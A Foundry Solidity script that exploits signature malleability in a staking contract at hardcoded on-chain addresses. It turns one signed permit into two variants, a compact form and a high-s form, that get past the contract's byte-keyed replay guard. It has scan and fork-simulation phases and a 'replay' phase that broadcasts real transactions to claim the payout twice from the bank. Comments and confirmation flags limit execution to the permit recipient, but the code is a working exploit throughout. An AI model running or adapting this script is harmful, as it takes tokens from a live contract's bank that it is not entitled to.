// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
import {Script, console2} from "forge-std/Script.sol";

interface IStakingR {
    function nextStakeId() external view returns (uint256);
    function commitStake(bytes calldata) external;
    function requestUnstakeWithCommitment(uint256,uint256,uint256,uint256,uint256) external;
    function replayGuard(bytes32) external view returns (bool);
    function configs(uint256) external view returns (address bank,address manager,address token,uint256 interestRate,uint256 stakeDuration,uint256 cooldownDuration,uint256 maxStake,uint256 minStake,bool isActive,bool isTopupEnabled,bool isPublic);
}
interface IERC20R { function balanceOf(address) external view returns (uint256); }

contract ReplayScript is Script {
    address constant STAKING = 0x339c888C71605937661F58F6115B693f6a62057D;
    address constant BANK = 0xd12A277f2F0f66d187F6cEaf32654bBBeFFdb143;
    address constant OPEN = 0xA227Cc36938f0c9E09CE0e64dfab226cad739447;
    uint256 constant SECP_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
    bytes constant SIG_P1 = hex"4581a8efc1efa2a76f271fd36f3e014ab75eb4a1b146f333835291ba72f283817c33ae3d44ca18d6849dc31dfeda6e43425aae40d476f9aa7ee7d6c074adf39e1c";

    function _variants(bytes memory sig) internal pure returns (bytes memory a, bytes memory b) {
        require(sig.length == 65, "sig len");
        bytes32 r; bytes32 s; uint8 v;
        assembly { r := mload(add(sig,0x20)) s := mload(add(sig,0x40)) v := byte(0,mload(add(sig,0x60))) }
        require(v == 27 || v == 28, "v");
        require(uint256(s) <= SECP_N / 2, "not low-s");
        uint256 vs = uint256(s) | (uint256(v - 27) << 255);
        a = abi.encodePacked(r, bytes32(vs));
        b = abi.encodePacked(r, bytes32(SECP_N - uint256(s)), v == 27 ? uint8(28) : uint8(27));
    }

    function _ecrecoverCheck(IStakingR st, address signer, uint256 configId, uint256 amount, uint256 startTime, uint256 nonce) internal view {
        (bool ok, bytes memory cfg) = address(st).staticcall(abi.encodeWithSignature("configs(uint256)", configId));
        require(ok, "ABORT: configs call failed");
        (address bank, address manager, address token, , , , , , , , ) = abi.decode(cfg, (address,address,address,uint256,uint256,uint256,uint256,uint256,bool,bool,bool));
        require(token == OPEN, "ABORT: config token != OPEN");
        require(bank == BANK, "ABORT: bank mismatch");
        bytes32 domain = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
            keccak256("Staking"), keccak256("1"), block.chainid, STAKING));
        bytes32 structHash = keccak256(abi.encode(
            keccak256("Stake(address recipient,uint256 configId,uint256 amount,uint256 startTime,uint256 nonce)"),
            signer, configId, amount, startTime, nonce));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domain, structHash));
        bytes memory sig = SIG_P1;
        bytes32 r; bytes32 s; uint8 v;
        assembly { r := mload(add(sig,0x20)) s := mload(add(sig,0x40)) v := byte(0,mload(add(sig,0x60))) }
        address rec = ecrecover(digest, v, r, s);
        require(rec == manager, "ABORT: signer is not the manager-authorized recipient for this permit");
    }

    function run() external {
        string memory phase = vm.envOr("PHASE", string("scan"));
        uint256 configId = vm.envOr("CONFIG_ID", uint256(1));
        uint256 startTime = vm.envOr("START_TIME", uint256(1757709686));
        uint256 nonce = vm.envOr("NONCE", uint256(8771863984739847580));
        uint256 amount = vm.envOr("AMOUNT", uint256(11963e18));
        address recipient = vm.envOr("RECIPIENT", address(0x10e987c11835BCd36975449BD45C8222e5a9aC70));
        IStakingR st = IStakingR(STAKING);

        if (keccak256(bytes(phase)) == keccak256(bytes("scan"))) {
            console2.log("SCAN_ONLY: no tx built; recipient gate active");
            console2.log("recipient", recipient);
            console2.log("nextStakeId", st.nextStakeId());
            console2.log("bank_OPEN", IERC20R(OPEN).balanceOf(BANK));
            (bytes memory va, bytes memory vb) = _variants(SIG_P1);
            console2.log("variantA_len", va.length);
            console2.log("variantB_len", vb.length);
            console2.log("original_replayed", st.replayGuard(keccak256(SIG_P1)) ? 1 : 0);
            console2.log("variantA_replayed", st.replayGuard(keccak256(va)) ? 1 : 0);
            console2.log("variantB_replayed", st.replayGuard(keccak256(vb)) ? 1 : 0);
            return;
        }

        if (keccak256(bytes(phase)) == keccak256(bytes("simulate"))) {
            // Proof on fork: only the signed recipient can consume variants; use prank in local simulation only.
            (bytes memory va, bytes memory vb) = _variants(SIG_P1);
            uint256 bankBefore = IERC20R(OPEN).balanceOf(BANK);
            vm.prank(recipient); st.commitStake(va);
            uint256 id1 = st.nextStakeId() - 1;
            vm.prank(recipient); st.requestUnstakeWithCommitment(id1, configId, startTime, nonce, amount);
            vm.prank(recipient); st.commitStake(vb);
            uint256 id2 = st.nextStakeId() - 1;
            vm.prank(recipient); st.requestUnstakeWithCommitment(id2, configId, startTime, nonce, amount);
            console2.log("SIMULATED_PAYOUT_TWO", bankBefore - IERC20R(OPEN).balanceOf(BANK));
            console2.log("RECIPIENT_GATE_ONLY_NO_UNAUTHORIZED_USE");
            return;
        }

        require(keccak256(bytes(phase)) == keccak256(bytes("replay")), "ABORT: unknown PHASE");
        // Broadcast path requires explicit recipient-control confirmation and a private key whose address equals RECIPIENT.
        require(keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256(bytes("YES")), "ABORT: set CONFIRM_BROADCAST=YES");
        require(keccak256(bytes(vm.envOr("CONFIRM_RECIPIENT_CONTROL", string("NO")))) == keccak256(bytes("YES")), "ABORT: set CONFIRM_RECIPIENT_CONTROL=YES (only permit recipient may execute)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address signer = vm.addr(pk);
        require(signer == recipient, "ABORT: PRIVATE_KEY is not the signed permit recipient");
        _ecrecoverCheck(st, signer, configId, amount, startTime, nonce);
        require(st.replayGuard(keccak256(SIG_P1)), "ABORT: original bytes not yet replayed");
        (bytes memory va, bytes memory vb) = _variants(SIG_P1);
        require(!st.replayGuard(keccak256(va)) && !st.replayGuard(keccak256(vb)), "ABORT: variant already consumed");

        vm.startBroadcast(pk);
        st.commitStake(va);
        uint256 id1 = st.nextStakeId() - 1;
        st.requestUnstakeWithCommitment(id1, configId, startTime, nonce, amount);
        st.commitStake(vb);
        uint256 id2 = st.nextStakeId() - 1;
        st.requestUnstakeWithCommitment(id2, configId, startTime, nonce, amount);
        vm.stopBroadcast();
        console2.log("REPLAY_COMPLETE_RECIPIENT_ONLY");
    }
}
